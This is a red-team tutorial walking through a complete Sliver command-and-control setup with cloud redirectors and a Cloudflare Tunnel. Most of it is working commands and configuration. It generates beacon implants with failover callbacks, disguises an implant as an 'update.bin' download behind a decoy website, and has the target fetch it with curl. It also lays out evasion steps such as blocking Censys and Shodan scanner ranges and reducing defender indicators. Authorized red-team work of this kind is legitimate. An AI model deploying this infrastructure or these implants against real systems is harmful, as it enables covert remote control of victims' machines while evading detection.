# Dual Cloud Redirector C2 Infrastructure - Complete Setup Guide

![Dual Cloud Redirector C2 Infrastructure](../assets/C2-infrastracture-img.png)

*Published: November 28, 2025*

> [!WARNING]
> **⚠️ IMPORTANT LEGAL AND ETHICAL DISCLAIMER**
>
> This infrastructure is designed for **authorized security testing only**:
> ✅ Penetration testing engagements (with written authorization)
> ✅ Red team exercises (within scope)
> ✅ Security research (controlled environments)
> ✅ Educational purposes (personal lab)
>
> **Unauthorized use is illegal and unethical:**
> ❌ Attacking systems without permission
> ❌ Unauthorized access to networks
> ❌ Data theft or destruction
> ❌ Deploying malware on systems you don't own
>
> **Legal requirements:**
> 1. Written authorization from target organization
> 2. Clearly defined scope and rules of engagement
> 3. NDA and liability agreements
> 4. Incident response plan
> 5. Post-engagement cleanup procedures
>
> **Always obtain explicit written permission before testing, stay within authorized scope, document all activities, report findings responsibly, and clean up all implants and infrastructure after testing.**

### Table of Contents

- [Overview](#overview)
- [Architecture](#architecture)
- [Prerequisites](#prerequisites)
- [Infrastructure Costs](#infrastructure-costs)
- [Phase 1: DNS Configuration](#phase-1)
- [Phase 2: Home Lab Cloudflare Tunnel Setup](#phase-2)
- [Phase 3: VPS Redirector Setup](#phase-3)
- [Phase 4: Sliver C2 Configuration](#phase-4)
- [Phase 5: Beacon Generation & Deployment](#phase-5)
- [Phase 6: Second Redirector Setup](#phase-6)
- [Troubleshooting](#troubleshooting)
- [Security Considerations](#security-considerations)

## Overview

This guide demonstrates how to build a professional-grade Command and Control (C2) infrastructure using cloud-based redirectors and Cloudflare Tunnel. The architecture provides:

- **Zero Public Exposure**: Home lab C2 server hidden behind Cloudflare Tunnel
- **Operational Flexibility**: Rotate/burn redirectors without touching the C2
- **Geographic Redundancy**: Multiple redirectors across different regions
- **Cost Optimization**: Snapshot-based deployment (~$2/month vs $13/month always-on)
- **Automatic Failover**: Client-side failover built into implants

> [!NOTE]
> **Use Case:** Authorized penetration testing, red team engagements, CTF competitions, security research, and educational purposes only.

## Architecture

```text
┌─────────────────────────────────────────────────────────────────────┐
│                         Target Environment                           │
└────────────┬────────────────────────────────────────────────────────┘
             │
             ├──► Fetches Implant: https://r1.example.com/downloads/
             │
             └──► Beacon Callback: https://r1.example.com/api/
                                   https://r2.example.com/api/ (failover)
                                          │
┌─────────────────────────────────────────┼──────────────────────────┐
│                    Cloud Layer          │                          │
│  ┌──────────────────────┐   ┌──────────▼──────────┐                │
│  │   Redirector 2       │   │   Redirector 1      │                │
│  │  r2.example.com      │   │  r1.example.com     │                │
│  │  203.0.113.20        │   │  203.0.113.10       │                │
│  │  (Amsterdam)         │   │  (New York)         │                │
│  │                      │   │                     │                │
│  │ Nginx Reverse Proxy  │   │ Nginx Reverse Proxy │                │
│  │ - Serves implants    │   │ - Serves implants   │                │
│  │ - Proxies beacons    │   │ - Proxies beacons   │                │
│  │ - Decoy website      │   │ - Decoy website     │                │
│  └──────────┬───────────┘   └──────────┬──────────┘                │
│             │                          │                           │
│             └──────────────┬───────────┘                           │
└────────────────────────────┼───────────────────────────────────────┘
                             │ Proxy to: https://c2.example.com/
                             │
                    ┌────────▼──────────┐
                    │  Cloudflare CDN   │
                    │  (Orange Cloud)   │
                    │  Hides tunnel IP  │
                    └────────┬──────────┘
                             │ Cloudflare Tunnel (QUIC/HTTP2)
┌────────────────────────────┼────────────────────────────────────────┐
│                    Home Lab│                                        │
│                    ┌───────▼────────┐                               │
│                    │ Cloudflare     │                               │
│                    │ Tunnel Daemon  │                               │
│                    │ (cloudflared)  │                               │
│                    └───────┬────────┘                               │
│                            │ Forwards to 127.0.0.1:443              │
│                    ┌───────▼────────┐                               │
│                    │  Sliver C2     │                               │
│                    │  Server        │                               │
│                    │  (Kali Linux)  │                               │
│                    └────────────────┘                               │
└─────────────────────────────────────────────────────────────────────┘
```

### Traffic Flow

1. **Implant Delivery**: Target downloads from `https://r1.example.com/downloads/` → Nginx serves from `/var/www/implants/`
2. **Beacon Callback**: Implant connects to `https://r1.example.com/api/` → Nginx proxies to `https://c2.example.com` → Cloudflare Tunnel routes to home lab Sliver at `127.0.0.1:443`
3. **Failover**: If r1 fails, implant automatically tries `https://r2.example.com/api/`

### DNS Structure

| Record | Type | Value | Cloudflare Proxy |
| --- | --- | --- | --- |
| r1.example.com | A | 203.0.113.10 | ☁️ Gray (DNS only) |
| r2.example.com | A | 203.0.113.20 | ☁️ Gray (DNS only) |
| c2.example.com | CNAME | tunnel-id.cfargotunnel.com | 🟧 Orange (Proxied) |

> [!NOTE]
> **Critical:** Redirectors use DNS-only (gray cloud) for direct connections. C2 uses proxied (orange cloud) to hide the tunnel endpoint.

## Prerequisites

### Home Lab Requirements

- Linux VM (Kali, Ubuntu, Debian) with internet access
- Static internal IP or persistent DHCP reservation
- Outbound port 7844 allowed (for Cloudflare Tunnel QUIC)
- 2GB+ RAM, 20GB+ disk space

### Cloud Resources

- Domain name (e.g., example.com via Namecheap, Cloudflare Registrar)
- Cloudflare account (free tier sufficient)
- VPS provider account:
  - DigitalOcean (recommended, easy snapshots)
  - Vultr, Linode, AWS Lightsail
- SSH key pair for VPS authentication

### Local Tools

- SSH client (OpenSSH, PuTTY)
- SCP/SFTP client for file transfers

### Software to Install

- **Home Lab**: Sliver C2, cloudflared, git
- **VPS**: Nginx, certbot, ufw, fail2ban
- **Optional**: doctl (DigitalOcean CLI)

## Infrastructure Costs

### Always-On Configuration

- Redirector 1 (NYC): $6/month (DigitalOcean 1GB droplet)
- Redirector 2 (AMS): $6/month (DigitalOcean 1GB droplet)
- Domain (.tech or .com): ~$1/month (annual amortized)
- Cloudflare: $0 (free tier)
- **Total: ~$13/month**

### Snapshot-Based Configuration (Recommended)

- Snapshot storage (25GB): ~$1.25/month
- Active droplet when deployed: $0.009/hour (~$6.48 if run for full month)
- Domain: ~$1/month
- Cloudflare: $0
- **Total when not deployed: ~$2.25/month**
- **Cost during engagement: ~$2.25/month + hourly rate**

### Optional Add-ons

- Reserved/Floating IP: +$4/month (static IP across redeploys)
- Cloudflare Load Balancer: +$5/month (automated DNS failover)

## Phase 1: DNS Configuration

### Step 1: Add Domain to Cloudflare

1. Log into Cloudflare dashboard
2. Click **Add a Site**
3. Enter your domain: `example.com`
4. Select **Free** plan
5. Cloudflare will scan existing DNS records
6. Copy the Cloudflare nameservers (e.g., `ns1.cloudflare.com`)
7. Update nameservers at your domain registrar
8. Wait for DNS propagation (5 minutes to 24 hours)

### Step 2: Create Redirector DNS Records

Go to **DNS** tab in Cloudflare and click **Add record** for each redirector:

**Redirector 1 (r1):**

- Type: `A` | Name: `r1` | IPv4: `203.0.113.10` (your VPS IP)
- Proxy status: ☁️ **DNS only** (gray cloud) ← CRITICAL
- TTL: Auto | Click **Save**

**Redirector 2 (r2):**

- Type: `A` | Name: `r2` | IPv4: `203.0.113.20` (your VPS IP)
- Proxy status: ☁️ **DNS only** (gray cloud) ← CRITICAL
- TTL: Auto | Click **Save**

> [!NOTE]
> **Important:** Do NOT create the c2 record manually - it will be auto-created by cloudflared in Phase 2.

### Step 3: Verify DNS Propagation

```text
# Check from your local machine
nslookup r1.example.com
nslookup r2.example.com

# Expected output:
# r1.example.com → 203.0.113.10
# r2.example.com → 203.0.113.20
```

## Phase 2: Home Lab Cloudflare Tunnel Setup

### Step 1: Install Cloudflared

**On Debian/Ubuntu/Kali (recommended):**

```text
# Download and install
wget https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64.deb
sudo dpkg -i cloudflared-linux-amd64.deb
cloudflared --version
```

**Alternative - universal binary:**

```text
wget https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64
sudo mv cloudflared-linux-amd64 /usr/local/bin/cloudflared
sudo chmod +x /usr/local/bin/cloudflared
```

### Step 2: Authenticate with Cloudflare

```text
cloudflared tunnel login
```

This opens a browser window. Select your domain (`example.com`) to authorize cloudflared. A certificate is saved to `~/.cloudflared/cert.pem`.

### Step 3: Create Tunnel

```text
cloudflared tunnel create homelab-c2

# Expected output:
# Tunnel credentials written to /home/user/.cloudflared/<tunnel-id>.json
# Created tunnel homelab-c2 with id <tunnel-id>
```

> [!NOTE]
> **Save the tunnel ID** - you'll need it for the config file.

### Step 4: Create Tunnel Configuration

**Create system-wide configuration directory:**

```text
sudo mkdir -p /etc/cloudflared

# Copy tunnel credentials to system location
sudo cp ~/.cloudflared/<tunnel-id>.json /etc/cloudflared/

# Create config file
sudo nano /etc/cloudflared/config.yml
```

**Add this configuration:**

```text
tunnel: homelab-c2
credentials-file: /etc/cloudflared/<tunnel-id>.json

ingress:
  - hostname: c2.example.com
    service: https://127.0.0.1:443
    originRequest:
      noTLSVerify: true
  - service: http_status:404
```

**Explanation:**

- `tunnel`: Name of your tunnel
- `credentials-file`: Path to tunnel credentials in `/etc/cloudflared/`
- `hostname`: The C2 domain that will route to this tunnel
- `service`: Local Sliver C2 server address
- `noTLSVerify`: Ignore self-signed cert from Sliver
- Final ingress: Catch-all returns 404

> [!NOTE]
> **Important:** Using `/etc/cloudflared/` prevents permission errors and ensures the tunnel service can access the credentials.

### Step 5: Route DNS to Tunnel

```text
cloudflared tunnel route dns homelab-c2 c2.example.com

# This automatically creates a CNAME record in Cloudflare:
# c2.example.com → <tunnel-id>.cfargotunnel.com (orange cloud, proxied)

# Verify in Cloudflare DNS dashboard:
# Go to DNS tab - you should see 'c2' record as CNAME with orange cloud
```

### Step 6: Test Tunnel Manually

```text
sudo cloudflared tunnel run homelab-c2

# Expected output:
# 2025-01-27T12:00:00Z INF Starting tunnel tunnelID=<id>
# 2025-01-27T12:00:01Z INF Connection registered connIndex=0 location=ATL
# 2025-01-27T12:00:01Z INF Connection registered connIndex=1 location=IAD

# If successful, press Ctrl+C to stop. We'll install it as a service next.
```

### Step 7: Install as System Service

```text
# Install cloudflared as a system service
sudo cloudflared service install

# The service will automatically use /etc/cloudflared/config.yml
```

> [!NOTE]
> **Note:** Since we already created the config in `/etc/cloudflared/`, the service installation will detect and use it automatically.

### Step 8: Start and Enable Service

```text
sudo systemctl start cloudflared
sudo systemctl enable cloudflared
sudo systemctl status cloudflared

# Check logs
sudo journalctl -u cloudflared -f
```

### Step 9: Verify Tunnel Connectivity

```text
# From external machine or online service
curl -I https://c2.example.com
# Expected: 502 Bad Gateway (C2 not running yet) or 404
# This confirms tunnel is routing correctly
```

## Phase 3: VPS Redirector Setup

### Step 1: Create VPS Instance

**DigitalOcean GUI:**

1. Log into DigitalOcean
2. Click **Create** → **Droplets**
3. **Choose Region**: New York (NYC1) or closest to targets
4. **Choose Image**: Ubuntu 22.04 LTS
5. **Choose Size**: Basic → $6/month (1GB RAM, 1 vCPU, 25GB SSD)
6. **Authentication**: SSH keys (upload your public key)
7. **Hostname**: `redirector-r1`
8. Click **Create Droplet**
9. Note the assigned IP address (e.g., 203.0.113.10)

> [!NOTE]
> **Update DNS:** Go to Cloudflare and update the `r1` A record with the real IP.

### Step 2: Initial SSH Connection

```text
ssh root@203.0.113.10

# Accept SSH fingerprint
# You should now be logged in as root
```

### Step 3: System Hardening

**Update system:**

```text
apt update && apt upgrade -y
```

**Create operator user with sudo privileges:**

```text
adduser operator
# Set password when prompted
# Press Enter for default values

# Add to sudo group
usermod -aG sudo operator

# Copy SSH keys to operator
rsync --archive --chown=operator:operator ~/.ssh /home/operator/
```

**Disable root SSH login and password authentication:**

```text
nano /etc/ssh/sshd_config

# Find and modify these settings:
PermitRootLogin no
PasswordAuthentication no

# Save and restart SSH
systemctl restart sshd
```

**Test operator login** (open a new terminal before closing root session):

```text
ssh operator@203.0.113.10

# If successful, close root session and continue as operator
```

### Step 4: Configure Firewall

```text
# Enable UFW
sudo ufw allow 22/tcp    # SSH
sudo ufw allow 80/tcp    # HTTP (for Let's Encrypt)
sudo ufw allow 443/tcp   # HTTPS
sudo ufw enable

# Verify
sudo ufw status verbose
```

### Step 5: Install fail2ban

```text
sudo apt install fail2ban -y
sudo systemctl enable fail2ban
sudo systemctl start fail2ban
```

### Step 6: Install Nginx

```text
sudo apt install nginx -y
sudo systemctl enable nginx
sudo systemctl start nginx

# Verify
curl http://localhost
# Should see "Welcome to nginx!"
```

### Step 7: Install Certbot (Let's Encrypt)

```text
sudo apt install certbot python3-certbot-nginx -y
```

### Step 8: Obtain SSL Certificate

```text
sudo certbot --nginx -d r1.example.com

# When prompted:
# - Email address: Enter a valid email (for renewal notifications)
# - Terms of Service: Y (agree)
# - Share email: N (optional)

# Certificate will be saved to:
# /etc/letsencrypt/live/r1.example.com/fullchain.pem
# /etc/letsencrypt/live/r1.example.com/privkey.pem

# Test auto-renewal:
sudo certbot renew --dry-run
```

### Step 9: Create Directory Structure and Decoy Page

```text
# Create directories
sudo mkdir -p /var/www/implants
sudo mkdir -p /var/www/decoy
sudo chown -R www-data:www-data /var/www/implants
sudo chown -R www-data:www-data /var/www/decoy

# Create simple decoy page
sudo nano /var/www/decoy/index.html
```

**Decoy page content:**

```text
<!DOCTYPE html>
<html>
<head>
    <title>Under Construction</title>
</head>
<body>
    <h1>Website Under Construction</h1>
    <p>This site is currently being updated. Please check back later.</p>
</body>
</html>
```

### Step 10: Configure Nginx Redirector

```text
# Backup default config
sudo cp /etc/nginx/sites-available/default /etc/nginx/sites-available/default.bak

# Create redirector config
sudo nano /etc/nginx/sites-available/redirector
```

**Redirector configuration:**

<details>
<summary>Show Nginx configuration</summary>

```nginx
# Block known scanners
geo $block_scanner {
    default 0;
    # Censys ranges
    167.94.138.0/24 1;
    167.94.145.0/24 1;
    167.248.133.0/24 1;
    # Shodan ranges
    71.6.135.0/24 1;
    71.6.146.0/24 1;
    71.6.167.0/24 1;
    66.240.192.0/24 1;
    66.240.219.0/24 1;
}

# HTTP server - redirect to HTTPS
server {
    listen 80;
    server_name r1.example.com;

    # Allow Let's Encrypt
    location /.well-known/acme-challenge/ {
        root /var/www/html;
    }

    # Redirect everything else to HTTPS
    location / {
        return 301 https://$server_name$request_uri;
    }
}

# HTTPS server
server {
    listen 443 ssl http2;
    server_name r1.example.com;

    # SSL Configuration
    ssl_certificate /etc/letsencrypt/live/r1.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/r1.example.com/privkey.pem;
    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_ciphers HIGH:!aNULL:!MD5;
    ssl_prefer_server_ciphers on;

    # Hide nginx version
    server_tokens off;

    # Block scanners
    if ($block_scanner) {
        return 404;
    }

    # Logging
    access_log /var/log/nginx/redirector_access.log;
    error_log /var/log/nginx/redirector_error.log;

    # Implant serving - downloads directory
    location /downloads/ {
        alias /var/www/implants/;
        autoindex off;
        add_header Content-Type application/octet-stream;
        add_header Content-Disposition 'attachment';
    }

    # Beacon forwarding - proxy to C2
    location /api/ {
        # Proxy to Cloudflare Tunnel C2
        proxy_pass https://c2.example.com/;

        # Preserve client information
        proxy_set_header Host c2.example.com;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;

        # WebSocket support for interactive sessions
        proxy_http_version 1.1;
        proxy_set_header Upgrade $http_upgrade;
        proxy_set_header Connection "upgrade";

        # Extended timeouts for long-polling beacons
        proxy_connect_timeout 300s;
        proxy_send_timeout 300s;
        proxy_read_timeout 300s;

        # Disable SSL verification (Cloudflare handles it)
        proxy_ssl_verify off;
    }

    # Health check endpoint
    location /health {
        access_log off;
        return 200 "OK\n";
        add_header Content-Type text/plain;
    }

    # Decoy site - root path
    location / {
        root /var/www/decoy;
        index index.html;
    }
}
```

</details>

```text
# Enable configuration and reload Nginx
sudo ln -s /etc/nginx/sites-available/redirector /etc/nginx/sites-enabled/
sudo rm /etc/nginx/sites-enabled/default  # Remove default site
sudo nginx -t  # Test configuration
sudo systemctl reload nginx
```

### Step 11: Test Redirector

```text
# Test health check
curl -I https://r1.example.com/health
# Expected: HTTP/2 200

# Test decoy site
curl https://r1.example.com/
# Expected: HTML content

# Test API proxy (C2 not running yet)
curl -I https://r1.example.com/api/
# Expected: HTTP/2 502 Bad Gateway (normal, C2 not running)

# Test downloads (no files yet)
curl -I https://r1.example.com/downloads/test.bin
# Expected: HTTP/2 404 Not Found (normal, no files uploaded)
```

### Step 12: Monitor Logs

```text
# Watch access logs
sudo tail -f /var/log/nginx/redirector_access.log

# Watch error logs
sudo tail -f /var/log/nginx/redirector_error.log
```

## Phase 4: Sliver C2 Configuration

### Step 1: Install Sliver

**On Kali Linux** (Sliver pre-installed):

```text
# Sliver should be available
which sliver-server
```

**On Ubuntu/Debian:**

```text
# Download latest release
curl https://sliver.sh/install | sudo bash

# Or manual installation
wget https://github.com/BishopFox/sliver/releases/latest/download/sliver-server_linux
sudo mv sliver-server_linux /usr/local/bin/sliver-server
sudo chmod +x /usr/local/bin/sliver-server
```

> [!NOTE]
> **For detailed Sliver installation:** See my comprehensive guide at [Getting Started with Sliver C2](../writeups/sliver-c2-getting-started.md)

## Phase 5: Beacon Generation & Deployment

### Step 1: Create HTTPS Job Listener

**In Sliver console:**

```text
sliver > jobs

sliver > https --lhost 127.0.0.1 --lport 443 --domain c2.example.com
```

**Parameters:**

- `--lhost`: Local IP address to bind the listener (127.0.0.1 for tunnel)
- `--lport`: Local port to bind the listener (443 for HTTPS)
- `--domain`: Domain name for the C2 server (c2.example.com)

**Expected output:**

```text
[*] Starting HTTPS :443 listener ...
[*] Successfully started job #1
```

**Verify listener is running:**

```text
sliver > jobs

 ID   Name    Protocol   Port
==== ======= ========== ======
 1    https   tcp        443
```

> [!NOTE]
> **Why bind to 127.0.0.1:**
> The listener binds to localhost because the Cloudflare Tunnel (cloudflared) forwards traffic from `c2.example.com` to `127.0.0.1:443`. This ensures the C2 server is never directly exposed to the internet.

### Step 2: Generate Beacon with Failover

**In Sliver console:**

```text
sliver > generate beacon \
  --http https://r1.example.com/api,https://r2.example.com/api \
  --os linux \
  --arch amd64 \
  --format elf \
  --save /tmp/linux_beacon
```

**Parameters:**

- `--http`: Callback URLs (comma-separated for failover)
- `--os`: Target operating system (linux, windows, darwin)
- `--arch`: Target architecture (amd64, arm64, arm, 386)
- `--format`: Output format (elf, exe, shellcode, shared, service)
- `--save`: Output path

**Output:**

```text
[*] Generating new linux/amd64 beacon implant binary (5m0s)
[*] Symbol obfuscation is enabled
[*] Build completed in 3s
[*] Implant saved to /tmp/linux_beacon
```

### Step 3: Verify Beacon Binary

```text
file /tmp/linux_beacon
# Expected: ELF 64-bit LSB executable, x86-64 (for amd64)

ls -lh /tmp/linux_beacon
# Check size (typically 8-15 MB)
```

### Step 4: Deploy Beacon to Redirector

```text
# Copy to redirector
scp /tmp/linux_beacon operator@r1.example.com:/tmp/

# SSH to redirector and move to implants directory
ssh operator@r1.example.com
sudo mv /tmp/linux_beacon /var/www/implants/update.bin
sudo chown www-data:www-data /var/www/implants/update.bin
sudo chmod 644 /var/www/implants/update.bin

# Verify
ls -la /var/www/implants/
# Should show: -rw-r--r-- 1 www-data www-data <size> update.bin
```

> [!NOTE]
> **Why these permissions:**
> `chown www-data:www-data`: Nginx runs as www-data user, needs ownership to read files
> `chmod 644`: Owner (www-data) can read/write, everyone else can only read. File is NOT executable by web server for security.

### Step 5: Test Implant Download

```text
# From local machine - test download
curl -I https://r1.example.com/downloads/update.bin
# Expected response:
# HTTP/2 200
# content-type: application/octet-stream
# content-disposition: attachment
# content-length: <size>

# Download and verify integrity
curl -o /tmp/test_beacon https://r1.example.com/downloads/update.bin
file /tmp/test_beacon
md5sum /tmp/test_beacon
md5sum /tmp/linux_beacon
# MD5 sums should match
```

### Step 6: Execute Beacon on Test System

**On target Linux system:**

```text
# Download beacon
curl -o /tmp/update https://r1.example.com/downloads/update.bin
```

### Step 7: Verify Beacon Callback

**In Sliver console:**

```text
sliver > beacons
```

**Expected output (after beacon interval + jitter):**

```text
 ID        Name             Transport  Remote Address       Hostname  Username  Operating System  Last Check-In
========  ===============  =========  ===================  ========  ========  ================  =============
 abc12345  SIMPLE_KOALA     https      203.0.113.10:443     testbox   user      linux/amd64       2m30s
```

> [!NOTE]
> **If beacon appears, SUCCESS!** The entire chain is working:
> Test System → r1.example.com/api/ → Nginx → c2.example.com → Cloudflare Tunnel → Sliver C2

### Step 8: Test Failover

```text
# Stop r1 redirector
ssh operator@r1.example.com
sudo systemctl stop nginx

# Wait for next beacon check-in (up to 5 minutes + jitter)
# In Sliver console:
sliver > beacons
# Beacon should still check in via r2.example.com
# Beacon will automatically try r2 when r1 fails - no manual intervention needed

# Restart r1
sudo systemctl start nginx
```

## Phase 6: Second Redirector Setup

### Step 1: Create Snapshot of r1

**Power off r1 droplet** (DigitalOcean dashboard):

1. Go to **Droplets**
2. Click on `redirector-r1`
3. Click **Power** → **Power Off**
4. Wait for status: "Off"

**Create snapshot:**

1. Click **Snapshots** tab
2. Click **Take Snapshot**
3. Name: `redirector-r1-configured-20250127`
4. Click **Take Snapshot**
5. Wait 2-5 minutes for completion

**Power r1 back on:**

1. Click **Power** → **Power On**

**Alternative: CLI (doctl)**

```text
# Install doctl
snap install doctl
doctl auth init  # Enter API token

# Power off
doctl compute droplet-action power-off <droplet-id>

# Create snapshot
doctl compute droplet-action snapshot <droplet-id> \
  --snapshot-name "redirector-r1-configured-20250127"

# List snapshots
doctl compute snapshot list --resource droplet

# Power on
doctl compute droplet-action power-on <droplet-id>
```

### Step 2: Deploy r2 from Snapshot

**DigitalOcean GUI:**

1. Go to **Images** → **Snapshots**
2. Find `redirector-r1-configured-20250127`
3. Click **⋮** (three dots) → **Create Droplet**
4. **Choose Size**: Same as r1 ($6/month, 1GB RAM)
5. **Authentication**: SSH keys (pre-selected from snapshot)
6. **Hostname**: `redirector-r2-active`
7. Click **Create Droplet**
8. **Note new IP**: e.g., 203.0.113.20

**CLI:**

```text
doctl compute droplet create redirector-r2-active \
  --image <snapshot-id> \
  --size s-1vcpu-1gb \
  --region ams3 \
  --ssh-keys <key-id>

# Get IP
doctl compute droplet list
```

### Step 3: Update DNS for r2

In Cloudflare dashboard:

1. Go to **DNS** tab
2. Find `r2.example.com` A record
3. Update IPv4 address to new r2 IP: `203.0.113.20`
4. Ensure **Proxy status**: ☁️ Gray (DNS only)
5. Click **Save**

```text
# Wait for DNS propagation
nslookup r2.example.com
# Should return new IP: 203.0.113.20
```

### Step 4: SSH to r2

```text
ssh operator@r2.example.com
# or use IP if DNS not propagated yet:
ssh operator@203.0.113.20
```

### Step 5: Customize r2 Configuration

```text
# Change hostname
sudo hostnamectl set-hostname redirector-r2

# Update Nginx configuration to use r2.example.com
sudo sed -i 's/r1\.example\.com/r2.example.com/g' /etc/nginx/sites-available/redirector

# Stop nginx temporarily
sudo systemctl stop nginx

# Remove old SSL certificate and generate new one
sudo certbot delete --cert-name r1.example.com
sudo certbot --nginx -d r2.example.com

# Test and start Nginx
sudo nginx -t
sudo systemctl start nginx
```

### Step 6: Deploy Implants to r2

```text
# Copy beacon from r1 or regenerate
scp /tmp/linux_beacon operator@r2.example.com:/tmp/
ssh operator@r2.example.com
sudo mv /tmp/linux_beacon /var/www/implants/update.bin
sudo chown www-data:www-data /var/www/implants/update.bin
sudo chmod 644 /var/www/implants/update.bin
```

### Step 7: Test r2 Redirector

```text
# Test all endpoints
curl -I https://r2.example.com/health
# Expected: HTTP/2 200

curl -I https://r2.example.com/downloads/update.bin
# Expected: HTTP/2 200

curl -I https://r2.example.com/api/
# Expected: HTTP/2 404 (Sliver responding)
```

## Troubleshooting

### Implant Not Downloading (404 Error)

```text
# Symptom
curl -I https://r1.example.com/downloads/update.bin
# HTTP/2 404 Not Found

# Diagnosis - check if file exists
ssh operator@r1.example.com
ls -la /var/www/implants/
```

**Common fixes:**

- File doesn't exist: Upload beacon to `/var/www/implants/`
- Wrong filename: Nginx serves exact filename (case-sensitive)
- Check nginx config: `location /downloads/` should alias to `/var/www/implants/`

### Implant Not Downloading (403 Forbidden)

```text
# Symptom
curl -I https://r1.example.com/downloads/update.bin
# HTTP/2 403 Forbidden

# Diagnosis - check permissions
ls -la /var/www/implants/update.bin

# Fix permissions
sudo chown www-data:www-data /var/www/implants/update.bin
sudo chmod 644 /var/www/implants/update.bin
```

### Nginx Can't Reach C2

```text
# Test from redirector
curl -I https://c2.example.com
# If fails, DNS issue or Cloudflare tunnel problem
```

## Security Considerations

### Scanner IP Blocking

Nginx configured to return 404 for known scanner IP ranges:

```text
# Censys ranges
167.94.138.0/24
167.94.145.0/24
167.248.133.0/24

# Shodan ranges
71.6.135.0/24
71.6.146.0/24
71.6.167.0/24
66.240.192.0/24
66.240.219.0/24
```

> [!NOTE]
> **Update list periodically** - scanners change IP ranges.

### User-Agent Filtering

**Optional** - add to nginx config to block non-browser requests:

```text
if ($http_user_agent !~* "Mozilla/5.0") {
    return 404;
}
```

**Trade-off:** Blocks some legitimate tools (curl, wget) but also blocks automated scanners.

### Indicators of Compromise (IOCs)

**What defenders might detect:**

1. **Network:**
   - Outbound HTTPS to unknown domain (r1.example.com)
   - Long-lived HTTPS connections
   - Regular beaconing patterns (mitigate with jitter)
2. **Endpoint:**
   - Unsigned binary execution
   - Memory allocation patterns (RWX pages)
   - Process injection indicators
3. **Infrastructure:**
   - WHOIS lookup of domain (use privacy protection)
   - Reverse DNS of redirector IP
   - TLS certificate transparency logs

**Mitigation:**

- Domain categorization (legitimate business category)
- Valid TLS certificates (Let's Encrypt)
- Decoy website content
- Traffic randomization (jitter, intervals)
- Consider domain fronting (advanced, beyond scope)

## Conclusion

You now have a professional C2 infrastructure with:

- **Stealth**: Home lab hidden behind Cloudflare Tunnel, zero public exposure
- **Flexibility**: Rotate redirectors in minutes without touching C2
- **Cost Efficiency**: Snapshot-based deployment (~$2/month when idle)
- **Scalability**: Add more redirectors as needed

### Next Steps

1. Practice deploying/destroying redirectors from snapshots
2. Test failover scenarios (stop r1, verify r2 takes over)
3. Experiment with beacon configurations
4. Develop custom stagers for different platforms
5. Implement monitoring and alerting (optional)

> [!WARNING]
> **Remember:** This infrastructure is a tool. Use it responsibly, legally, and ethically.

## Additional Resources

### Sliver Documentation

- [Official docs: sliver.sh/docs](https://sliver.sh/docs)
- [GitHub: github.com/BishopFox/sliver](https://github.com/BishopFox/sliver)
- [Wiki: github.com/BishopFox/sliver/wiki](https://github.com/BishopFox/sliver/wiki)

### Cloudflare Tunnel

- [Documentation](https://developers.cloudflare.com/cloudflare-one/connections/connect-apps/)
- [Setup guide](https://developers.cloudflare.com/cloudflare-one/connections/connect-apps/install-and-setup/tunnel-guide/)

### DigitalOcean

- [Droplet docs](https://docs.digitalocean.com/products/droplets/)
- [Snapshots guide](https://docs.digitalocean.com/products/images/snapshots/)
- [doctl CLI](https://docs.digitalocean.com/reference/doctl/)

### Nginx

- [Official docs](https://nginx.org/en/docs/)
- [Reverse proxy guide](https://docs.nginx.com/nginx/admin-guide/web-server/reverse-proxy/)

### Let's Encrypt / Certbot

- [Getting started](https://letsencrypt.org/getting-started/)
- [Certbot docs](https://eff-certbot.readthedocs.io/)
